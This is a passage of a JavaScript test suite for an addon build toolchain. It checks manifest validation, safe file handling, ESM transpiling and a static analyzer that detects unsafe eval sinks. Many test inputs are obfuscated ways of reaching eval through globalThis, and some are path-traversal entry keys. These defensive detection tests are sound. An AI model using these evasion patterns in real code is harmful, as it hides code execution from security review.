    // 7. ag-addon swap rollback restores existing dist/ when second rename fails, and rejects non-regular entry in dist/
    const swapProj = path.join(tmpDir, 'swap-proj');
    fs.mkdirSync(path.join(swapProj, 'src'), { recursive: true });
    fs.writeFileSync(path.join(swapProj, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(path.join(swapProj, 'addon-manifest.json'), JSON.stringify(createV4Manifest(), null, 2), 'utf8');
    assert.equal(agAddonCli.cmdBuildOrPack(swapProj, 'build').ok, true);
    const prevDistContent = fs.readFileSync(path.join(swapProj, 'dist', 'src', 'index.js'), 'utf8');

    let renameCount = 0;
    fs.renameSync = (from, to) => {
      renameCount += 1;
      if (renameCount === 2) {
        const err = new Error('EXDEV simulated swap failure');
        err.code = 'EXDEV';
        throw err;
      }
      return origRename.call(fs, from, to);
    };
    const failedSwap = agAddonCli.cmdBuildOrPack(swapProj, 'build');
    fs.renameSync = origRename;
    assert.equal(failedSwap.ok, false);
    assert.equal(fs.readFileSync(path.join(swapProj, 'dist', 'src', 'index.js'), 'utf8'), prevDistContent);

    const distIdx = fs.realpathSync(path.join(swapProj, 'dist', 'src', 'index.js'));
    Reflect.set(fs, 'lstatSync', (p, opts) => {
      if (path.resolve(String(p)).toLowerCase() === distIdx.toLowerCase()) {
        return {
          nlink: 1n,
          isSymbolicLink: () => false,
          isDirectory: () => false,
          isFile: () => false,
        };
      }
      return origLstat.call(fs, p, opts);
    });
    const nonRegDist = agAddonCli.cmdBuildOrPack(swapProj, 'build');
    Reflect.set(fs, 'lstatSync', origLstat);
    assert.equal(nonRegDist.ok, false);
    assert.ok(nonRegDist.errors.some((e) => /non-regular/i.test(e)));
  } finally {
    fs.readdirSync = origReaddir;
    Reflect.set(fs, 'lstatSync', origLstat);
    fs.renameSync = origRename;
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-18: manifest-normalizer excludeDirs dedupe, remote-bootstrap entryKey guards, test-host mainHook-only guard, and ESM import/re-export forms', async () => {
  const tmpDir = makeTempDir('extenra-v6-misc-');
  try {
    // 1. manifest-normalizer deduplicates excludeDirs case-insensitively and ignores blanks
    const norm = normalizeManifest(
      createV4Manifest({
        entry: {
          rendererBundle: {
            rootDir: './src/',
            entryFile: './index.js',
            format: 'cjs',
            excludeDirs: ['Tests', 'tests', '', 'Fixtures/Sub'],
          },
        },
      })
    );
    assert.deepEqual(norm.entry.rendererBundle.excludeDirs, ['Tests', 'Fixtures/Sub']);

    // 2. remote-bootstrap registerAddon rejects malformed entryKeys, non-v4 schemaVersion, and legacy run
    const fakeWin = {};
    for (const badKey of ['', 'x'.repeat(513), '/abs.js', 'C:drive.js', 'a\x01.js', 'a\\b.js', '../esc.js', 'cfg.json']) {
      const res = registerAddon(
        {
          pluginMeta: { schemaVersion: 4, pluginId: 'com.ex.rb' },
          entryKey: badKey,
          registerModules: () => {},
        },
        fakeWin
      );
      assert.equal(res.ok, false, `Expected entryKey rejection for ${JSON.stringify(badKey)}`);
    }
    const v3Reg = registerAddon({ pluginMeta: { schemaVersion: 3, pluginId: 'com.ex.v3' }, entryKey: 'index.js', registerModules: () => {} }, fakeWin);
    assert.equal(v3Reg.ok, false);
    const legacyRunReg = registerAddon(
      { pluginMeta: { schemaVersion: 4, pluginId: 'com.ex.leg' }, entryKey: 'index.js', run: () => {}, registerModules: () => {} },
      fakeWin
    );
    assert.equal(legacyRunReg.ok, false);

    // 3. test-host mountPluginDir rejects mainHook-only manifest lacking rendererBundle
    const mhDir = path.join(tmpDir, 'mh-only');
    fs.mkdirSync(path.join(mhDir, 'main'), { recursive: true });
    fs.writeFileSync(path.join(mhDir, 'main', 'hook.js'), 'module.exports = () => {};', 'utf8');
    fs.writeFileSync(
      path.join(mhDir, 'addon-manifest.json'),
      JSON.stringify({
        schemaVersion: 4,
        apiVersion: 3,
        pluginId: 'com.example.mhonly',
        displayName: 'MH Only',
        version: '1.0.0',
        trustLevel: 'trusted',
        capabilities: ['mainHook'],
        entry: { mainHookScript: 'main/hook.js' },
        isolation: { noTranslate: true, i18nSelfManaged: false },
      }),
      'utf8'
    );
    const host = createTestHost({ surface: 'desktop' });
    await assert.rejects(() => host.mountPluginDir(mhDir), /ERR_MISSING_RENDERER_ENTRY/);

    // 4. esm-cjs-transpiler: side-effect import, JSON default import, namespace import, and re-export
    const esmDir = path.join(tmpDir, 'esm-rich');
    const cjsOut = path.join(tmpDir, 'cjs-rich');
    fs.mkdirSync(esmDir, { recursive: true });
    fs.writeFileSync(path.join(esmDir, 'side.mjs'), 'export const s = 1;\n', 'utf8');
    fs.writeFileSync(path.join(esmDir, 'cfg.json'), '{"ver":6}\n', 'utf8');
    fs.writeFileSync(path.join(esmDir, 'ns.mjs'), 'export const A = "a";\nexport const B = "b";\n', 'utf8');
    fs.writeFileSync(path.join(esmDir, 'reexp.mjs'), 'export { A as RENAMED } from "./ns.mjs";\n', 'utf8');
    fs.writeFileSync(
      path.join(esmDir, 'index.mjs'),
      'import "./side.mjs";\nimport cfg from "./cfg.json";\nimport * as ns from "./ns.mjs";\nimport { RENAMED } from "./reexp.mjs";\nexport default function setup(ctx) { ctx.events.emit("ok", { v: cfg.ver, a: ns.A, r: RENAMED }); }\n',
      'utf8'
    );
    const tr = transpileEsmTreeToCjsDir(esmDir, cjsOut, { acorn });
    assert.ok(tr && fs.existsSync(path.join(cjsOut, 'index.js')));
    assert.ok(fs.existsSync(path.join(cjsOut, 'cfg.json')));
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-19: js-sink-analyzer catches bound map/reduce/filter callbacks, lexical module-this arrows, and multi-branch boundCall/boundFn merges', () => {
  // 1. Bound callbacks passed to Array.prototype.map, reduce, reduceRight, and filter (including truthy-identifier filter)
  const boundMapRes = agAddonCli.scanUnsafeSinksAst(`
    function prefix(p, s) { return p + s; }
    const k = ['val'].map(prefix.bind(null, 'e'))[0];
    globalThis[k]('1');
  `);
  assert.equal(boundMapRes.ok, false);

  const boundReduceRes = agAddonCli.scanUnsafeSinksAst(`
    function joinWith(sep, acc, cur) { return acc + sep + cur; }
    const k = ['e', 'v', 'a', 'l'].reduce(joinWith.bind(null, ''), '');
    globalThis[k]('1');
  `);
  assert.equal(boundReduceRes.ok, false);

  const boundFilterRes = agAddonCli.scanUnsafeSinksAst(`
    const keepTruthy = (x) => x;
    const picked = ['', 'eval'].filter(keepTruthy)[0];
    globalThis[picked]('1');
  `);
  assert.equal(boundFilterRes.ok, false);

  // 2. Module top-level arrow capturing lexical module `this` (exports) across modules
  const modLexThisRes = analyzeModuleGraph(
    new Map([
      ['a.js', 'exports.k = "eval"; exports.get = () => this.k;'],
      ['index.js', 'const a = require("./a"); module.exports = () => globalThis[a.get()]("1");'],
    ]),
    'index.js'
  );
  assert.equal(modLexThisRes.ok, false);

  // 3. Multi-branch boundCall & boundFn merges (0-arg with different thisArg, 3+ same-tag/same-fn joins)
  const multiBoundCallMerge = agAddonCli.scanUnsafeSinksAst(`
    const s1 = '  safe  ';
    const s2 = '  eval  ';
    let fn0 = s1.trim.bind(s1);
    if (Math.random() > 0.5) fn0 = s2.trim.bind(s2);
    globalThis[fn0()]('1');
  `);
  assert.equal(multiBoundCallMerge.ok, false);

  const sameTagThreeArgs = agAddonCli.scanUnsafeSinksAst(`
    const base = 'e';
    let f = base.concat.bind(base, 'x');
    if (Math.random() > 0.2) f = base.concat.bind(base, 'y');
    if (Math.random() > 0.4) f = base.concat.bind(base, 'val');
    if (Math.random() > 0.6) f = base.concat.bind(base, 'z');
    globalThis[f()]('1');
  `);
  assert.equal(sameTagThreeArgs.ok, false);

  const multiBoundFnZeroArg = agAddonCli.scanUnsafeSinksAst(`
    function readK() { return this.k; }
    const o1 = { k: 'safe' };
    const o2 = { k: 'eval' };
    let g = readK.bind(o1);
    if (Math.random() > 0.5) g = readK.bind(o2);
    globalThis[g()]('1');
  `);
  assert.equal(multiBoundFnZeroArg.ok, false);

  const multiBoundFnSameFnThreeArgs = agAddonCli.scanUnsafeSinksAst(`
    function pick(a, b) { return a + b; }
    let g = pick.bind(null, 'a', 'b');
    if (Math.random() > 0.2) g = pick.bind(null, 'c', 'd');
    if (Math.random() > 0.4) g = pick.bind(null, 'ev', 'al');
    if (Math.random() > 0.6) g = pick.bind(null, 'e', 'f');
    globalThis[g()]('1');
  `);
  assert.equal(multiBoundFnSameFnThreeArgs.ok, false);

  // 4. Object overflow (>64 keys) lookupDirectObjProp merges objOverflow into existing key and blocks sink
  const objOverflowLookup = [
    'const bag = { target: "safe" };',
    ...Array.from({ length: 70 }, (_, i) => `bag.k${i} = ${i === 68 ? '"eval"' : '"ok"'};`),
    'globalThis[bag.target]("1");',
  ].join('\n');
  const objOvRes = agAddonCli.scanUnsafeSinksAst(objOverflowLookup);
  assert.equal(objOvRes.ok, false);
});

test('TC-V600-20: ag-addon malformed/array/invalid-schema manifests and esm-cjs-transpiler forbidden syntax & stubbed unsafe filenames fail closed', () => {
  const tmpDir = makeTempDir('extenra-v6-cli2-');
  const origReaddir = fs.readdirSync;
  try {
    // 1. ag-addon cmdBuildOrPack rejects malformed JSON, array JSON, and schema-invalid --from-esm manifests
    const badJsonDir = path.join(tmpDir, 'bad-json');
    fs.mkdirSync(badJsonDir, { recursive: true });
    fs.writeFileSync(path.join(badJsonDir, 'addon-manifest.json'), '{broken', 'utf8');
    const badJsonRes = agAddonCli.cmdBuildOrPack(badJsonDir, 'build');
    assert.equal(badJsonRes.ok, false);
    assert.equal(badJsonRes.reason, 'ERR_MANIFEST_INVALID_JSON');

    const arrJsonDir = path.join(tmpDir, 'arr-json');
    fs.mkdirSync(arrJsonDir, { recursive: true });
    fs.writeFileSync(path.join(arrJsonDir, 'addon-manifest.json'), '[]', 'utf8');
    const arrJsonRes = agAddonCli.cmdBuildOrPack(arrJsonDir, 'build');
    assert.equal(arrJsonRes.ok, false);
    assert.ok(arrJsonRes.errors.some((e) => /must be an object/i.test(e)));

    const badEsmSchemaDir = path.join(tmpDir, 'bad-esm-schema');
    fs.mkdirSync(path.join(badEsmSchemaDir, 'esm'), { recursive: true });
    fs.writeFileSync(path.join(badEsmSchemaDir, 'esm', 'index.mjs'), 'export default function() {}\n', 'utf8');
    fs.writeFileSync(
      path.join(badEsmSchemaDir, 'addon-manifest.json'),
      JSON.stringify({ schemaVersion: 3, pluginId: 'bad id!' }),
      'utf8'
    );
    const badEsmSchemaRes = agAddonCli.cmdBuildOrPack(badEsmSchemaDir, 'build', { fromEsm: 'esm' });
    assert.equal(badEsmSchemaRes.ok, false);

    // 2. esm-cjs-transpiler rejects unsupported syntax: dynamic import(), import.meta, top-level await, export * from, non-default JSON import
    const filesMap = new Map([
      ['b.mjs', 'export const x = 1;'],
      ['data.json', '{"k":1}'],
    ]);
    for (const badSrc of [
      'import("./b.mjs");',
      'const u = import.meta.url; void u;',
      'await Promise.resolve(1);',
      'export * from "./b.mjs";',
      'import { k } from "./data.json"; void k;',
      'export var a = 1;',
      'export let a = 1;',
    ]) {
      assert.throws(() => transpileSingleEsmModule(badSrc, 'index.mjs', filesMap, acorn));
    }

    // 3. esm-cjs-transpiler stubbed readdirSync rejects Windows reserved names and POSIX case collisions
    const stubEsmDir = path.join(tmpDir, 'stub-esm');
    const stubOutDir = path.join(tmpDir, 'stub-out');
    fs.mkdirSync(stubEsmDir, { recursive: true });
    fs.writeFileSync(path.join(stubEsmDir, 'index.mjs'), 'export default function() {}\n', 'utf8');
    const realStubEsm = fs.realpathSync(stubEsmDir);

    fs.readdirSync = (dir, opts) => {
      if (path.resolve(String(dir)).toLowerCase() === realStubEsm.toLowerCase()) {
        return [{ name: 'CON.mjs', isSymbolicLink: () => false }];
      }
      return origReaddir.call(fs, dir, opts);
    };
    assert.throws(() => transpileEsmTreeToCjsDir(stubEsmDir, stubOutDir, { acorn }), /unsafe-entry-name/);

    const realStubIndex = fs.realpathSync(path.join(stubEsmDir, 'index.mjs'));
    const origLstatEsm = fs.lstatSync;
    fs.readdirSync = (dir, opts) => {
      if (path.resolve(String(dir)).toLowerCase() === realStubEsm.toLowerCase()) {
        return [
          { name: 'index.mjs', isSymbolicLink: () => false },
          { name: 'INDEX.mjs', isSymbolicLink: () => false },
        ];
      }
      return origReaddir.call(fs, dir, opts);
    };
    Reflect.set(fs, 'lstatSync', (p, opts) => {
      if (path.basename(String(p)) === 'INDEX.mjs') return origLstatEsm.call(fs, realStubIndex, opts);
      return origLstatEsm.call(fs, p, opts);
    });
    try {
      assert.throws(() => transpileEsmTreeToCjsDir(stubEsmDir, stubOutDir, { acorn }), /case-collision/);
    } finally {
      Reflect.set(fs, 'lstatSync', origLstatEsm);
      fs.readdirSync = origReaddir;
    }
  } finally {
    fs.readdirSync = origReaddir;
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-21: js-sink-analyzer enforces unconverged 40-module SCC widening, ctor defineProperty bound getter, dynamic export-origin overflow, and boundFn/boundCall saturation', () => {
  // 1. 40-module reverse-relay cycle exceeds MAX_BUNDLE_FP_ROUNDS (6x6=36) and triggers bundleUnconverged widening fail-closed
  const bigRing = new Map();
  for (let i = 0; i < 40; i += 1) {
    const next = (i + 1) % 40;
    if (i === 39) {
      bigRing.set(`c${i}.js`, 'const n = require("./c0"); exports.v = n.seed ? "eval" : "safe";');
    } else if (i === 0) {
      bigRing.set(`c${i}.js`, 'const n = require("./c1"); exports.seed = "go"; exports.v = n.v;');
    } else {
      bigRing.set(`c${i}.js`, `const n = require("./c${next}"); exports.v = n.v;`);
    }
  }
  bigRing.set('index.js', 'const c0 = require("./c0"); module.exports = () => globalThis[c0.v]("1");');
  const ringRes = analyzeModuleGraph(bigRing, 'index.js');
  assert.equal(ringRes.ok, false);

  // 2. Constructor Object.defineProperty(this, key, { get: fn.bind(...) }) catches bound getter sink
  const ctorBoundGetter = agAddonCli.scanUnsafeSinksAst(`
    function retVal(v) { return v; }
    class Hidden {
      constructor() {
        Object.defineProperty(this, 'sink', { get: retVal.bind(null, 'eval') });
      }
    }
    const h = new Hidden();
    globalThis[h.sink]('1');
  `);
  assert.equal(ctorBoundGetter.ok, false);

  // 3. Cross-module dynamic property traversal on exported object widens export origin to FOLD_OVERFLOW
  const dynOriginRes = analyzeModuleGraph(
    new Map([
      ['store.js', 'exports.box = { inner: "safe" }; exports.arr = ["ok"];'],
      ['mut.js', 'const s = require("./store"); const k = Math.random() > 0.5 ? "box" : "other"; const sub = s[k]; sub.inner = "eval"; const a = s.arr; a[0] = "eval"; a[55] = "Function"; exports.done = 1;'],
      ['index.js', 'const s = require("./store"); require("./mut"); module.exports = () => globalThis[s.box.inner]("1");'],
    ]),
    'index.js'
  );
  assert.equal(dynOriginRes.ok, false);

  // 4. Cross-module globalThis >64 keys (objOverflow) + dynamic computed key (HAS_DYNAMIC_KEY) fails closed
  const bigGlobalLines = [
    ...Array.from({ length: 68 }, (_, i) => `globalThis.gk${i} = ${i === 66 ? '"eval"' : '"ok"'};`),
    'const dk = globalThis.__unknown || "x";',
    'globalThis[dk] = "eval";',
    'exports.ok = 1;',
  ].join('\n');
  const bigGlobalRes = analyzeModuleGraph(
    new Map([
      ['g.js', bigGlobalLines],
      ['index.js', 'require("./g"); module.exports = () => globalThis[globalThis.gk66]("1");'],
    ]),
    'index.js'
  );
  assert.equal(bigGlobalRes.ok, false);

  // 5. Bound predicate passed to Array.prototype.filter propagates sink element
  const boundFilterPred = agAddonCli.scanUnsafeSinksAst(`
    function eqTarget(target, item) { return item === target; }
    const kept = ['safe', 'eval'].filter(eqTarget.bind(null, 'eval'));
    globalThis[kept[0]]('1');
  `);
  assert.equal(boundFilterPred.ok, false);

  // 6. Saturating >MAX_FN_NODES (14 distinct bound functions) triggers mergeSingleBoundFn overflow fail-closed
  const fnDecls = Array.from({ length: 14 }, (_, i) => `function f${i}(v) { return v; }`).join('\n');
  const fnBranches = Array.from(
    { length: 14 },
    (_, i) => `if (Math.random() > ${(i * 0.05).toFixed(2)}) h = f${i}.bind(null, ${i === 13 ? '"eval"' : `"k${i}"`});`
  ).join('\n');
  const satBoundFnRes = agAddonCli.scanUnsafeSinksAst(`${fnDecls}\nlet h = f0.bind(null, "k0");\n${fnBranches}\nglobalThis[h()]("1");`);
  assert.equal(satBoundFnRes.ok, false);
});

test('TC-V600-22: js-sink-analyzer exercises boundCall/boundFn same-args/cyclic/saturation merges, overflow coercion/reduce/filter, and outerProgramAst widening', () => {
  // 1. Same-args different-thisArg boundCall & boundFn merges + cyclic self-bound object
  const sameArgsBoundCall = agAddonCli.scanUnsafeSinksAst(`
    const s1 = 'safe';
    const s2 = 'eval';
    const b1 = s1.slice.bind(s1, 0);
    const b2 = s2.slice.bind(s2, 0);
    let b = b1;
    if (Math.random() > 0.5) b = b2;
    globalThis[b()]('1');
  `);
  assert.equal(sameArgsBoundCall.ok, false);

  const sameArgsBoundFn = agAddonCli.scanUnsafeSinksAst(`
    function getPref(suffix) { return this.p + suffix; }
    const o1 = { p: 'sa' };
    const o2 = { p: 'ev' };
    const g1 = getPref.bind(o1, 'al');
    const g2 = getPref.bind(o2, 'al');
    let g = g1;
    if (Math.random() > 0.5) g = g2;
    globalThis[g()]('1');
  `);
  assert.equal(sameArgsBoundFn.ok, false);

  const cyclicBoundObj = agAddonCli.scanUnsafeSinksAst(`
    function readSelf() { return this.k; }
    const o1 = { k: 'safe' };
    const o2 = { k: 'eval' };
    o1.fn = readSelf.bind(o1);
    o2.fn = readSelf.bind(o2);
    let cur = o1;
    if (Math.random() > 0.5) cur = o2;
    globalThis[cur.fn()]('1');
  `);
  assert.equal(cyclicBoundObj.ok, false);

  // 2. Saturating >MAX_BOUND_CALLS (26 distinct tags/arities) triggers mergeSingleBoundCall overflow fail-closed
  const bcBranches = [
    'const s = "eval";',
    'let f = s.slice.bind(s, 0);',
    ...Array.from({ length: 13 }, (_, i) => `if (Math.random() > 0.1) f = s.concat.bind(s, ${Array(i + 1).fill('""').join(',')});`),
    ...Array.from({ length: 13 }, (_, i) => `if (Math.random() > 0.2) f = s.padEnd.bind(s, ${4 + i}, "");`),
    'globalThis[f()]("1");',
  ].join('\n');
  assert.equal(agAddonCli.scanUnsafeSinksAst(bcBranches).ok, false);

  // 3. Overflow callback feeding toString coercion, Array.prototype.reduce, and Array.prototype.filter fails closed
  const ovDecls = Array.from({ length: 14 }, (_, i) => `function c${i}(a, b) { return a || b || "ok"; }`).join('\n');
  const ovPick = Array.from({ length: 14 }, (_, i) => `if (Math.random() > 0.1) cb = c${i}.bind(null, "k${i}");`).join('\n');
  const ovCoerce = `${ovDecls}\nlet cb = c0.bind(null, "k0");\n${ovPick}\nconst t = { toString: cb };\nglobalThis[t + ""]("1");`;
  assert.equal(agAddonCli.scanUnsafeSinksAst(ovCoerce).ok, false);

  const ovReduce = `${ovDecls}\nlet cb = c0.bind(null, "k0");\n${ovPick}\nconst r = ["a", "b"].reduce(cb, "x");\nglobalThis[r]("1");`;
  assert.equal(agAddonCli.scanUnsafeSinksAst(ovReduce).ok, false);

  const ovFilter = `${ovDecls}\nlet cb = c0.bind(null, "k0");\n${ovPick}\nconst kept = ["safe", "eval"].filter(cb);\nglobalThis[kept[0]]("1");`;
  assert.equal(agAddonCli.scanUnsafeSinksAst(ovFilter).ok, false);

  // 4. outerProgramAst + 40-module unconverged ring exercises outerBuilder widening & propagation
  const outerAst = acorn.parse('const outerSafe = "ok";', { ecmaVersion: 'latest', sourceType: 'script' });
  const ring = new Map();
  for (let i = 0; i < 40; i += 1) {
    const next = (i + 1) % 40;
    if (i === 39) ring.set(`c${i}.js`, 'const n = require("./c0"); exports.v = n.seed ? "eval" : "safe";');
    else if (i === 0) ring.set(`c${i}.js`, 'const n = require("./c1"); exports.seed = "go"; exports.v = n.v;');
    else ring.set(`c${i}.js`, `const n = require("./c${next}"); exports.v = n.v;`);
  }
  ring.set('index.js', 'const c0 = require("./c0"); module.exports = () => globalThis[c0.v]("1");');
  const outerRingRes = analyzeModuleGraph(ring, 'index.js', { outerProgramAst: outerAst });
  assert.equal(outerRingRes.ok, false);

  // 5. Malformed custom Acorn parser returning broken wrapper AST fails closed with wrapper-ast-invariant-failed
  const brokenAcornRes = analyzeModuleGraph(new Map([['index.js', 'module.exports = () => {};']]), 'index.js', {
    acorn: { parse: () => ({ type: 'Program', body: [] }) },
  });
  assert.equal(brokenAcornRes.ok, false);
  assert.ok(brokenAcornRes.violations.some((v) => v.includes('wrapper-ast-invariant-failed')));
});

test('TC-V600-23: ag-addon oversized dist guard & --from-esm edges, snapshot unsafe roots/ino=0 fallback, and ESM class/scope/mutation guards', () => {
  const tmpDir = makeTempDir('extenra-v6-final-');
  const origReaddir = fs.readdirSync;
  const origLstat = fs.lstatSync;
  try {
    // 1. ag-addon assertSafeExistingDistTree rejects >4096 entries in existing dist/
    const projDir = path.join(tmpDir, 'oversize-proj');
    fs.mkdirSync(path.join(projDir, 'src'), { recursive: true });
    fs.writeFileSync(path.join(projDir, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(
      path.join(projDir, 'addon-manifest.json'),
      JSON.stringify(
        createV4Manifest({
          entry: { rendererBundle: { rootDir: './src///', entryFile: 'index.js', format: 'cjs' } },
        }),
        null,
        2
      ),
      'utf8'
    );
    const firstBuild = agAddonCli.cmdBuildOrPack(projDir, 'build');
    assert.equal(firstBuild.ok, true, `Expected trailing-slash rootDir build ok: ${JSON.stringify(firstBuild.errors)}`);

    const realDist = fs.realpathSync(path.join(projDir, 'dist'));
    const fake4097 = Array.from({ length: 4097 }, (_, i) => `f${i}.js`);
    fs.readdirSync = (dir, opts) => {
      if (path.resolve(String(dir)).toLowerCase() === realDist.toLowerCase()) return fake4097;
      return origReaddir.call(fs, dir, opts);
    };
    Reflect.set(fs, 'lstatSync', (p, opts) => {
      if (/^f\d+\.js$/.test(path.basename(String(p)))) {
        return { nlink: 1n, isSymbolicLink: () => false, isDirectory: () => false, isFile: () => true };
      }
      return origLstat.call(fs, p, opts);
    });
    const oversizeRes = agAddonCli.cmdBuildOrPack(projDir, 'build');
    fs.readdirSync = origReaddir;
    Reflect.set(fs, 'lstatSync', origLstat);
    assert.equal(oversizeRes.ok, false);
    assert.ok(oversizeRes.errors.some((e) => /oversized/i.test(e)));

    // 2. ag-addon --from-esm rejects missing mainHookScript and empty esm/ missing entryFile
    const esmProj = path.join(tmpDir, 'esm-missing');
    fs.mkdirSync(path.join(esmProj, 'esm'), { recursive: true });
    fs.writeFileSync(path.join(esmProj, 'esm', 'other.mjs'), 'export const x = 1;\n', 'utf8');
    fs.writeFileSync(
      path.join(esmProj, 'addon-manifest.json'),
      JSON.stringify(
        createV4Manifest({
          pluginId: 'com.example.esmmiss',
          trustLevel: 'trusted',
          capabilities: ['renderer', 'mainHook'],
          entry: {
            rendererBundle: { rootDir: 'src', entryFile: 'index.js', format: 'cjs' },
            mainHookScript: 'main/missing-hook.js',
          },
        }),
        null,
        2
      ),
      'utf8'
    );
    assert.equal(agAddonCli.cmdBuildOrPack(esmProj, 'build', { fromEsm: 'esm' }).ok, false);

    fs.writeFileSync(
      path.join(esmProj, 'addon-manifest.json'),
      JSON.stringify(createV4Manifest({ pluginId: 'com.example.esmmiss2' }), null, 2),
      'utf8'
    );
    assert.equal(agAddonCli.cmdBuildOrPack(esmProj, 'build', { fromEsm: 'esm' }).ok, false);

    // 3. renderer-bundle-snapshot: unsafe pluginRootDir/format/rootDir, nested excludeDirs, and ino===0n cycle-key fallback
    assert.throws(() => snapshotRendererBundleInMemory('', { rootDir: 'src', entryFile: 'index.js', format: 'cjs' }), /ERR_BUNDLE_UNSAFE_PATH/);
    assert.throws(() => snapshotRendererBundleInMemory(projDir, { rootDir: 'src', entryFile: 'index.js', format: 'esm' }), /ERR_BUNDLE_UNSAFE_PATH/);
    assert.throws(() => snapshotRendererBundleInMemory(projDir, { rootDir: '/abs', entryFile: 'index.js', format: 'cjs' }), /ERR_BUNDLE_UNSAFE_PATH/);
    assert.throws(() => snapshotRendererBundleInMemory(projDir, { rootDir: 'a\\b', entryFile: 'index.js', format: 'cjs' }), /ERR_BUNDLE_UNSAFE_PATH/);

    const exPlug = path.join(tmpDir, 'ex-nested');
    fs.mkdirSync(path.join(exPlug, 'src', 'skip', 'deep'), { recursive: true });
    fs.writeFileSync(path.join(exPlug, 'src', 'index.js'), 'module.exports = () => {};', 'utf8');
    fs.writeFileSync(path.join(exPlug, 'src', 'skip', 'deep', 'bad.json'), '{broken', 'utf8');
    const realExSrc = fs.realpathSync(path.join(exPlug, 'src'));
    Reflect.set(fs, 'lstatSync', (p, opts) => {
      const st = origLstat.call(fs, p, opts);
      if (path.resolve(String(p)).toLowerCase() === realExSrc.toLowerCase()) {
        return {
          dev: st.dev,
          ino: 0n,
          nlink: st.nlink,
          size: st.size,
          mtimeNs: st.mtimeNs,
          ctimeNs: st.ctimeNs,
          isSymbolicLink: () => false,
          isDirectory: () => true,
          isFile: () => false,
        };
      }
      return st;
    });
    const snapIno0 = snapshotRendererBundleInMemory(exPlug, {
      rootDir: 'src',
      entryFile: 'index.js',
      format: 'cjs',
      excludeDirs: ['skip'],
    });
    Reflect.set(fs, 'lstatSync', origLstat);
    assert.equal(snapIno0.fileCount, 1);

    // 4. esm-cjs-transpiler: class decl, block-scoped fn/class/catch/for shadowing, class field `this`, top-level `this` & Update/ForOf export mutation rejections
    const richClassSrc = [
      'class Helper { val = this.init(); static { const s = 1; void s; } init() { return 1; } }',
      'function run(arr) {',
      '  { function inner() {} class InnerC {} void inner; void InnerC; }',
      '  for (let i = 0; i < arr.length; i += 1) { void i; }',
      '  for (const x of arr) { void x; }',
      '  try { return new Helper(); } catch (err) { return err; }',
      '}',
      'export { Helper, run };',
    ].join('\n');
    const richOut = transpileSingleEsmModule(richClassSrc, 'rich.mjs', new Map(), acorn);
    assert.match(richOut.cjsSource, /exports\.Helper = Helper;/);
    assert.match(richOut.cjsSource, /exports\.run = run;/);

    assert.throws(() => transpileSingleEsmModule('const x = this; export { x };', 't1.mjs', new Map(), acorn), /top-level-this-forbidden/);
    assert.throws(() => transpileSingleEsmModule('function f() {} f++; export { f };', 't2.mjs', new Map(), acorn), /mutated-export-binding/);
    assert.throws(() => transpileSingleEsmModule('function f() {} for (f of [1]) {} export { f };', 't3.mjs', new Map(), acorn), /mutated-export-binding/);
  } finally {
    fs.readdirSync = origReaddir;
    Reflect.set(fs, 'lstatSync', origLstat);
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-24: build-remote rejects missing snapshots, integrity mismatches, unresolved descriptors, and malformed guard/boot/outer AST shapes', () => {
  const tmpDir = makeTempDir('extenra-v6-br-');
  try {
    // 1. buildRemoteRuntimeBundleSource rejects packedAddon without bundleSnapshot
    assert.throws(
      () => buildRemoteRuntimeBundleSource({ packedAddons: [{ pluginMeta: { pluginId: 'com.ex.nosnap' } }] }),
      /ERR_PACKED_ADDON_BUNDLE_INVALID/
    );

    // 2. buildAddonUserscript rejects manifest integrity SHA-256 mismatch and missing rendererBundle
    const badShaPlug = path.join(tmpDir, 'bad-sha');
    fs.mkdirSync(path.join(badShaPlug, 'src'), { recursive: true });
    fs.writeFileSync(path.join(badShaPlug, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    const badShaManPath = path.join(badShaPlug, 'addon-manifest.json');
    fs.writeFileSync(
      badShaManPath,
      JSON.stringify(
        createV4Manifest({
          pluginId: 'com.ex.badsha',
          integrity: { rendererBundleSha256: '0'.repeat(64) },
        }),
        null,
        2
      ),
      'utf8'
    );
    assert.throws(
      () =>
        buildAddonUserscript({
          manifestPath: badShaManPath,
          pluginDir: badShaPlug,
          targetDir: path.join(tmpDir, 'out1'),
          hostLibUrl: 'https://example.invalid/host.js',
          hostLibSha256: 'a'.repeat(64),
        }),
      /ERR_MANIFEST_BUNDLE_INTEGRITY_MISMATCH/
    );

    const mhOnlyPlug = path.join(tmpDir, 'mh-only-remote');
    fs.mkdirSync(path.join(mhOnlyPlug, 'main'), { recursive: true });
    fs.writeFileSync(path.join(mhOnlyPlug, 'main', 'hook.js'), 'module.exports = () => {};\n', 'utf8');
    const mhManPath = path.join(mhOnlyPlug, 'addon-manifest.json');
    fs.writeFileSync(
      mhManPath,
      JSON.stringify({
        schemaVersion: 4,
        apiVersion: 3,
        pluginId: 'com.ex.mhrem',
        displayName: 'MH',
        version: '1.0.0',
        trustLevel: 'trusted',
        capabilities: ['mainHook'],
        entry: { mainHookScript: 'main/hook.js' },
        isolation: { noTranslate: true, i18nSelfManaged: false },
      }),
      'utf8'
    );
    assert.throws(
      () =>
        buildAddonUserscript({
          manifestPath: mhManPath,
          pluginDir: mhOnlyPlug,
          targetDir: path.join(tmpDir, 'out2'),
          hostLibUrl: 'https://example.invalid/host.js',
          hostLibSha256: 'a'.repeat(64),
        }),
      /ERR_UNSUPPORTED_HOST_CAPABILITY/
    );

    // 3. verifyRemoteBundleAst negative guards: unresolved identifier arg, bad missing guard, bad typeof guard, bad rt ternary, bad warn args/callee, outer fn/class capture
    const validReg = `function(defineJs, defineJson) {
      'use strict';
      defineJs("index.js", function(${REMOTE_PARAM_STR}) {
        'use strict';
        module.exports = function() {};
      });
    }`;
    const validDesc = `{ pluginMeta: { pluginId: "com.ex.g" }, entryKey: "index.js", registerModules: ${validReg} }`;

    const badWrappers = [
      // Unresolved descriptor identifier
      `(function() { const rt = globalThis.__addonHostRemoteRuntime; rt.registerAddon(undeclaredDesc); })();`,
      // Missing guard with non-warn statement before return
      `(function(d) { const rt = globalThis.__addonHostRemoteRuntime; if (!rt) { void 0; return; } rt.registerAddon(d); })(${validDesc});`,
      // Invalid typeof guard property name
